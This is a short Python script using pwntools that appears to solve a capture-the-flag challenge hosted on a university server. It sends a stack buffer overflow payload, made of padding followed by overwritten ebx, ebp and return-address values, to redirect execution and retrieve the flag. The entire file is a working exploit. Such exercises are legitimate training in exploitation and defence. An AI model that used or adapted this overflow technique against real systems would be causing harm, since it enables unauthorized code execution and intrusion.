from pwn import *

LINK = 'mustard.stt.rnl.tecnico.ulisboa.pt'
PORT = 25155

s = remote(LINK, PORT)

# ebx , ebp , eip
s.sendline(b"a"*0x24 + p32(0x804a001) + p32(0xffffceb9) + p32(0x080487d9))

flag = s.recvuntil(b"}").decode()
print(f"Flag: {flag}")
